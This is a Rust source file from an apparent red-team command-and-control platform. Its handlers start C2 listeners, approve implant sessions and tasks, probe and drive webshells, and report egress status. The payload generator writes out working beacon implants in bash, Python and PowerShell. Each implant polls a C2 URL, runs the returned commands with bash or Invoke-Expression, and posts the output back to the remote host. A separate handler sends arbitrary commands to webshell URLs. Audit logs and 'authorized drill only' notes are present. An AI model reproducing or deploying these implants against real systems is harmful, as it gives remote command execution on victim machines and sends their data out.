//! P2 红队与后渗透增强：C2 listener 启停/按监听器生成 Payload、会话/任务审批别名、
//! WebShell 连通性探测/批量探测/受审计命令交互/资产登记/审计时间线、出口状态总览。

use crate::auth::{CurrentUser, require};
use crate::engine::record_activity;
use crate::state::AppState;
use crate::util::{ApiResp, body_i64, body_str, db_err, json_ok};
use axum::extract::{Path, State};
use axum::{Extension, Json};
use ruoyi_core::response::{ApiError, RuoYi};
use ruoyi_core::time::now_string;
use ruoyi_domain::Asset;
use serde_json::{Value, json};
use std::time::Duration;

fn base_url(state: &AppState) -> String {
    if !state.config.public_base_url.is_empty() {
        state.config.public_base_url.clone()
    } else {
        format!("http://{}", state.config.addr)
    }
}

// ==================== C2 listener 启停 / Payload 生成 ====================

pub async fn c2_listener_start(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(listener_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(row) = state
        .db
        .query_one(
            "SELECT name FROM biz_c2_listener WHERE listener_id = ?",
            &[json!(listener_id)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("C2 listener 不存在"));
    };
    state
        .db
        .update(
            "biz_c2_listener",
            "listener_id",
            listener_id,
            &[("status", json!("active"))],
        )
        .map_err(db_err)?;
    record_activity(
        &state,
        0,
        "c2_listener_start",
        &user.user_name,
        &format!(
            "C2 listener #{}（{}）已启动",
            listener_id,
            row["name"].as_str().unwrap_or("")
        ),
        json!({ "listenerId": listener_id }),
    );
    json_ok(RuoYi::ok_msg_data(
        "C2 listener 已启动（active）",
        json!({ "listenerId": listener_id, "status": "active" }),
    ))
}

pub async fn c2_listener_stop(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(listener_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(row) = state
        .db
        .query_one(
            "SELECT name FROM biz_c2_listener WHERE listener_id = ?",
            &[json!(listener_id)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("C2 listener 不存在"));
    };
    state
        .db
        .update(
            "biz_c2_listener",
            "listener_id",
            listener_id,
            &[("status", json!("disabled"))],
        )
        .map_err(db_err)?;
    record_activity(
        &state,
        0,
        "c2_listener_stop",
        &user.user_name,
        &format!(
            "C2 listener #{}（{}）已停用",
            listener_id,
            row["name"].as_str().unwrap_or("")
        ),
        json!({ "listenerId": listener_id }),
    );
    json_ok(RuoYi::ok_msg_data(
        "C2 listener 已停用（disabled）",
        json!({ "listenerId": listener_id, "status": "disabled" }),
    ))
}

pub async fn c2_listener_payload(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(listener_id): Path<i64>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(row) = state
        .db
        .query_one("SELECT listener_id AS id, name, token, path, mode, callback_addr AS callbackAddr FROM biz_c2_listener WHERE listener_id = ?", &[json!(listener_id)])
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("C2 listener 不存在"));
    };
    let token = row["token"].as_str().unwrap_or("");
    let beacon_url = {
        let cb = row["callbackAddr"].as_str().unwrap_or("");
        if cb.starts_with("http://") || cb.starts_with("https://") {
            cb.to_string()
        } else {
            format!("{}/c2/beacon/{token}", base_url(&state))
        }
    };
    let kind = {
        let k = body_str(&body, "kind").to_lowercase();
        if k.is_empty() { "bash".into() } else { k }
    };
    let implant = {
        let i = body_str(&body, "implant");
        if i.is_empty() {
            format!("imp-{}", &uuid::Uuid::new_v4().simple().to_string()[..8])
        } else {
            i
        }
    };
    let interval = body
        .get("interval")
        .and_then(|v| v.as_u64())
        .unwrap_or(10)
        .clamp(3, 300);
    let payload = match kind.as_str() {
        "bash" => format!(
            "#!/usr/bin/env bash\n# ruoyi C2 HTTP Beacon（仅授权演练）\nBEACON='{beacon_url}'\nIMPLANT='{implant}'\nwhile true; do\n  RESP=$(curl -s -m 15 -X POST \"$BEACON\" -H 'Content-Type: application/json' -d \"{{\\\"action\\\":\\\"poll\\\",\\\"implantId\\\":\\\"$IMPLANT\\\"}}\")\n  echo \"$RESP\"\n  CMD=$(printf '%s' \"$RESP\" | sed -n 's/.*\"command\":\"\\([^\"]*\\)\".*/\\1/p')\n  if [ -n \"$CMD\" ]; then\n    OUT=$(bash -lc \"$CMD\" 2>&1 | head -c 4000)\n    curl -s -m 15 -X POST \"$BEACON\" -H 'Content-Type: application/json' -d \"{{\\\"action\\\":\\\"result\\\",\\\"implantId\\\":\\\"$IMPLANT\\\",\\\"taskId\\\":$(printf '%s' \"$RESP\" | sed -n 's/.*\"taskId\":\\([0-9]*\\).*/\\1/p' | head -1),\\\"output\\\":\\\"$(printf '%s' \"$OUT\" | sed 's/\"/\\\\\"/g' | tr '\\n' ' ')\\\"}}\"\n  fi\n  sleep {interval}\ndone\n"
        ),
        "python" => format!(
            "#!/usr/bin/env python3\n# ruoyi C2 HTTP Beacon（仅授权演练）\nimport json, subprocess, time, urllib.request\nBEACON = \"{beacon_url}\"\nIMPLANT = \"{implant}\"\ndef post(body):\n    req = urllib.request.Request(BEACON, data=json.dumps(body).encode(), headers={{\"Content-Type\": \"application/json\"}})\n    return json.loads(urllib.request.urlopen(req, timeout=15).read().decode() or \"{{}}\")\nwhile True:\n    try:\n        resp = post({{\"action\": \"poll\", \"implantId\": IMPLANT}})\n        cmd = resp.get(\"command\")\n        if cmd:\n            out = subprocess.run([\"bash\", \"-lc\", cmd], capture_output=True, text=True, timeout=60)\n            post({{\"action\": \"result\", \"implantId\": IMPLANT, \"taskId\": resp.get(\"taskId\"), \"output\": (out.stdout + out.stderr)[:4000]}})\n    except Exception as e:\n        print(\"beacon error:\", e)\n    time.sleep({interval})\n"
        ),
        "powershell" => format!(
            "# ruoyi C2 HTTP Beacon（仅授权演练）\n$Beacon = '{beacon_url}'\n$Implant = '{implant}'\nwhile ($true) {{\n  $body = @{{ action = 'poll'; implantId = $Implant }} | ConvertTo-Json -Compress\n  $resp = Invoke-RestMethod -Method Post -Uri $Beacon -ContentType 'application/json' -Body $body\n  if ($resp.command) {{\n    $out = (Invoke-Expression $resp.command 2>&1 | Out-String).Substring(0, [Math]::Min(4000, $out.Length))\n    $res = @{{ action = 'result'; implantId = $Implant; taskId = $resp.taskId; output = $out }} | ConvertTo-Json -Compress\n    Invoke-RestMethod -Method Post -Uri $Beacon -ContentType 'application/json' -Body $res | Out-Null\n  }}\n  Start-Sleep -Seconds {interval}\n}}\n"
        ),
        "http" => serde_json::to_string_pretty(&json!({
            "protocol": "ruoyi-c2-http-beacon/1.0",
            "beaconUrl": beacon_url,
            "token": token,
            "implantId": implant,
            "intervalSeconds": interval,
            "register": { "method": "POST", "body": { "action": "register", "implantId": implant } },
            "poll": { "method": "POST", "body": { "action": "poll", "implantId": implant } },
            "result": { "method": "POST", "body": { "action": "result", "implantId": implant, "taskId": 0, "output": "..." } },
            "note": "植入体注册与每条命令都需运营者在控制台人工审批；仅用于已获授权的演练"
        }))
        .unwrap_or_default(),
        _ => return Err(ApiError::bad_request("kind 仅支持 bash/python/powershell/http")),
    };
    record_activity(
        &state,
        0,
        "c2_payload_generated",
        &user.user_name,
        &format!(
            "为 C2 listener #{} 生成 {kind} Payload（{implant}）",
            listener_id
        ),
        json!({ "listenerId": listener_id, "kind": kind, "implantId": implant }),
    );
    json_ok(RuoYi::ok_msg_data(
        "Payload 已生成",
        json!({
            "listenerId": listener_id,
            "listenerName": row["name"],
            "kind": kind,
            "implantId": implant,
            "beaconUrl": beacon_url,
            "payload": payload,
            "note": "仅授权演练；植入体注册与任务均需人工审批"
        }),
    ))
}

pub async fn c2_session_approve(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(session_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .update(
            "biz_c2_session",
            "session_id",
            session_id,
            &[("status", json!("approved"))],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "植入体会话已批准",
        json!({ "sessionId": session_id, "status": "approved" }),
    ))
}

pub async fn c2_task_approve(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(task_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .update(
            "biz_c2_task",
            "task_id",
            task_id,
            &[
                ("status", json!("approved")),
                ("approved_by", json!(user.user_name)),
                ("updated_at", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "任务已批准，等待植入体轮询",
        json!({ "taskId": task_id, "status": "approved" }),
    ))
}

pub async fn c2_task_cancel(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(task_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    state
        .db
        .update(
            "biz_c2_task",
            "task_id",
            task_id,
            &[
                ("status", json!("cancelled")),
                ("approved_by", json!(user.user_name)),
                ("updated_at", json!(now_string())),
            ],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_msg_data(
        "任务已取消",
        json!({ "taskId": task_id, "status": "cancelled" }),
    ))
}

// ==================== WebShell 台账增强（探测 / 交互 / 登记资产 / 审计时间线） ====================

fn audit_ws(state: &AppState, webshell_id: i64, action: &str, detail: &str, actor: &str) {
    let _ = state.db.insert(
        "biz_webshell_audit",
        &[
            ("webshell_id", json!(webshell_id)),
            ("action", json!(action)),
            (
                "detail",
                json!(crate::context::truncate_bytes(detail, 1000)),
            ),
            ("actor", json!(actor)),
            ("create_time", json!(now_string())),
        ],
    );
}

async fn probe_one(state: &AppState, row: &Value, actor: &str) -> Value {
    let id = row["webshellId"].as_i64().unwrap_or(0);
    let url = row["url"].as_str().unwrap_or("").to_string();
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(8))
        .redirect(reqwest::redirect::Policy::limited(2))
        .build();
    let started = std::time::Instant::now();
    let (ok, status_code, detail, preview) = match client {
        Ok(c) => match c
            .get(&url)
            .header("User-Agent", "ruoyi-webshell-probe/1.0")
            .send()
            .await
        {
            Ok(resp) => {
                let code = resp.status().as_u16();
                let body = resp.text().await.unwrap_or_default();
                let alive = code < 500;
                (
                    alive,
                    code,
                    if alive {
                        format!("HTTP {code}")
                    } else {
                        format!("HTTP {code} 服务端异常")
                    },
                    crate::context::truncate_bytes(&body, 400),
                )
            }
            Err(e) => (false, 0u16, e.to_string(), String::new()),
        },
        Err(e) => (false, 0u16, e.to_string(), String::new()),
    };
    let st = if ok { "alive" } else { "dead" };
    let _ = state.db.update(
        "biz_webshell",
        "webshell_id",
        id,
        &[("status", json!(st)), ("update_time", json!(now_string()))],
    );
    audit_ws(state, id, "probe", &format!("{detail}"), actor);
    json!({ "webshellId": id, "name": row["name"], "url": url, "ok": ok, "status": st, "statusCode": status_code, "latencyMs": started.elapsed().as_millis() as i64, "detail": detail, "preview": preview })
}

pub async fn webshell_probe(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(webshell_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(row) = state
        .db
        .query_one(
            "SELECT webshell_id AS webshellId, name, url FROM biz_webshell WHERE webshell_id = ?",
            &[json!(webshell_id)],
        )
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("台账记录不存在"));
    };
    let v = probe_one(&state, &row, &user.user_name).await;
    json_ok(RuoYi::ok_data(v))
}

pub async fn webshell_probe_all(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let rows = state
        .db
        .query_json("SELECT webshell_id AS webshellId, name, url FROM biz_webshell ORDER BY webshell_id DESC LIMIT 50", &[])
        .map_err(db_err)?;
    let mut results = Vec::new();
    for r in &rows {
        results.push(probe_one(&state, r, &user.user_name).await);
    }
    let alive = results.iter().filter(|r| r["ok"] == true).count();
    json_ok(RuoYi::ok_msg_data(
        &format!(
            "探测完成：{} 可用 / {} 共 {} 条",
            alive,
            results.len(),
            results.len()
        ),
        json!({ "total": results.len(), "alive": alive, "results": results }),
    ))
}

pub async fn webshell_exec(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(webshell_id): Path<i64>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let command = body_str(&body, "command");
    if command.trim().is_empty() {
        return Err(ApiError::bad_request("command 不能为空"));
    }
    let Some(row) = state
        .db
        .query_one("SELECT webshell_id AS webshellId, task_id AS taskId, name, url, kind FROM biz_webshell WHERE webshell_id = ?", &[json!(webshell_id)])
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("台账记录不存在"));
    };
    let url = row["url"].as_str().unwrap_or("").to_string();
    let param = {
        let p = body_str(&body, "param");
        if p.is_empty() { "cmd".into() } else { p }
    };
    let method = {
        let m = body_str(&body, "method").to_uppercase();
        if m.is_empty() { "POST".into() } else { m }
    };
    let client = reqwest::Client::builder()
        .timeout(Duration::from_secs(15))
        .build()
        .map_err(|e| ApiError::error(e.to_string()))?;
    let started = std::time::Instant::now();
    let resp = if method == "GET" {
        client
            .get(&url)
            .query(&[(param.as_str(), command.as_str())])
            .send()
            .await
    } else {
        client
            .post(&url)
            .form(&[(param.as_str(), command.as_str())])
            .send()
            .await
    };
    let task_id = row["taskId"].as_i64().unwrap_or(0);
    match resp {
        Ok(r) => {
            let code = r.status().as_u16();
            let text = r.text().await.unwrap_or_default();
            let preview = crate::context::truncate_bytes(&text, 4000);
            audit_ws(
                &state,
                webshell_id,
                "exec",
                &format!(
                    "{method} {param}=<{} chars> → HTTP {code}（{} bytes）",
                    command.len(),
                    text.len()
                ),
                &user.user_name,
            );
            if task_id > 0 {
                record_activity(
                    &state,
                    task_id,
                    "webshell_exec",
                    &user.user_name,
                    &format!("WebShell 台账 #{} 受审计交互 → HTTP {code}", webshell_id),
                    json!({ "webshellId": webshell_id, "statusCode": code, "commandChars": command.len() }),
                );
            }
            json_ok(RuoYi::ok_data(json!({
                "ok": code < 400,
                "webshellId": webshell_id,
                "statusCode": code,
                "elapsedMs": started.elapsed().as_millis() as i64,
                "output": preview,
                "audit": "已写入 biz_webshell_audit 审计时间线"
            })))
        }
        Err(e) => {
            audit_ws(
                &state,
                webshell_id,
                "exec_failed",
                &format!("{method} {param}=<{} chars> 失败：{e}", command.len()),
                &user.user_name,
            );
            json_ok(RuoYi::ok_data(
                json!({ "ok": false, "webshellId": webshell_id, "error": e.to_string(), "elapsedMs": started.elapsed().as_millis() as i64 }),
            ))
        }
    }
}

pub async fn webshell_register_asset(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(webshell_id): Path<i64>,
    Json(body): Json<Value>,
) -> ApiResp {
    require(&user, "business:task:edit")?;
    let Some(row) = state
        .db
        .query_one("SELECT webshell_id AS id, task_id AS taskId, name, url, kind FROM biz_webshell WHERE webshell_id = ?", &[json!(webshell_id)])
        .map_err(db_err)?
    else {
        return Err(ApiError::not_found("台账记录不存在"));
    };
    let task_id = {
        let t = body_i64(&body, "taskId");
        if t > 0 {
            t
        } else {
            row["taskId"].as_i64().unwrap_or(0)
        }
    };
    if task_id <= 0 {
        return Err(ApiError::bad_request("需要 taskId（台账未关联任务）"));
    }
    let url = row["url"].as_str().unwrap_or("");
    let host = ruoyi_domain::scope::extract_host(url)
        .ok_or_else(|| ApiError::bad_request("无法从 URL 解析主机"))?;
    let scheme = if url.starts_with("https://") {
        "https"
    } else {
        "http"
    };
    let exists = state
        .db
        .query_one("SELECT asset_id AS id FROM biz_asset WHERE task_id = ? AND host = ? AND service = 'webshell'", &[json!(task_id), json!(host)])
        .map_err(db_err)?;
    let asset_id = if let Some(r) = exists {
        r["id"].as_i64().unwrap_or(0)
    } else {
        let id = state
            .db
            .create_asset(&Asset {
                task_id,
                host: host.clone(),
                ip: host.clone(),
                port: 0,
                protocol: scheme.into(),
                service: "webshell".into(),
                fingerprint: format!("webshell:{}", row["kind"].as_str().unwrap_or("unknown")),
                source: "webshell".into(),
                status: "active".into(),
                in_scope: true,
                create_time: now_string(),
                update_time: now_string(),
                ..Default::default()
            })
            .map_err(db_err)?;
        id
    };
    let _ = state.db.refresh_task_counts(task_id);
    audit_ws(
        &state,
        webshell_id,
        "register_asset",
        &format!("登记资产 {host}（assetId={asset_id}，taskId={task_id}）"),
        &user.user_name,
    );
    record_activity(
        &state,
        task_id,
        "webshell_asset",
        &user.user_name,
        &format!("WebShell 台账 #{} 登记为资产 {host}", webshell_id),
        json!({ "assetId": asset_id, "host": host }),
    );
    json_ok(RuoYi::ok_msg_data(
        "已登记为任务资产",
        json!({ "assetId": asset_id, "taskId": task_id, "host": host }),
    ))
}

pub async fn webshell_audit_list(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
    Path(webshell_id): Path<i64>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let rows = state
        .db
        .query_json(
            "SELECT audit_id AS auditId, webshell_id AS webshellId, action, detail, actor, create_time AS createTime FROM biz_webshell_audit WHERE webshell_id = ? ORDER BY audit_id DESC LIMIT 200",
            &[json!(webshell_id)],
        )
        .map_err(db_err)?;
    json_ok(RuoYi::ok_data(Value::Array(rows)))
}

// ==================== 出口状态总览 ====================

pub async fn egress_status(
    State(state): State<AppState>,
    Extension(user): Extension<CurrentUser>,
) -> ApiResp {
    require(&user, "business:task:query")?;
    let active = state
        .db
        .config_by_key("biz.egress.active")
        .ok()
        .flatten()
        .and_then(|v| v.parse::<i64>().ok())
        .unwrap_or(0);
    let ssh_list = state
        .db
        .query_json("SELECT egress_id AS egressId, name, host, port, username, auth_type AS authType, status FROM biz_egress_ssh ORDER BY egress_id", &[])
        .unwrap_or_default();
    let proxy_total = state
        .db
        .query_i64("SELECT COUNT(*) FROM biz_proxy", &[])
        .unwrap_or(0);
    let proxy_enabled = state
        .db
        .query_i64("SELECT COUNT(*) FROM biz_proxy WHERE enabled = 1", &[])
        .unwrap_or(0);
    let proxy_effective = state
        .db
        .query_one("SELECT url FROM biz_proxy WHERE enabled = 1 ORDER BY latency_ms ASC, proxy_id ASC LIMIT 1", &[])
        .ok()
        .flatten()
        .and_then(|r| r["url"].as_str().map(|s| s.to_string()));
    let tunnels = crate::capabilities::tunnel_list(&state);
    let listener_count = state.listeners.list().len();
    json_ok(RuoYi::ok_data(json!({
        "activeEgressId": active,
        "sshEgress": ssh_list,
        "proxyPool": { "total": proxy_total, "enabled": proxy_enabled, "effective": proxy_effective },
        "tunnels": tunnels,
        "listeners": listener_count,
        "sshCapability": crate::capabilities::ssh_capability(),
        "note": "任务级出口在任务首次构建 Agent 时冻结为只读回执（GET /business/task/{id}/egress）；代理池全部停用时 fail-closed"
    })))
}
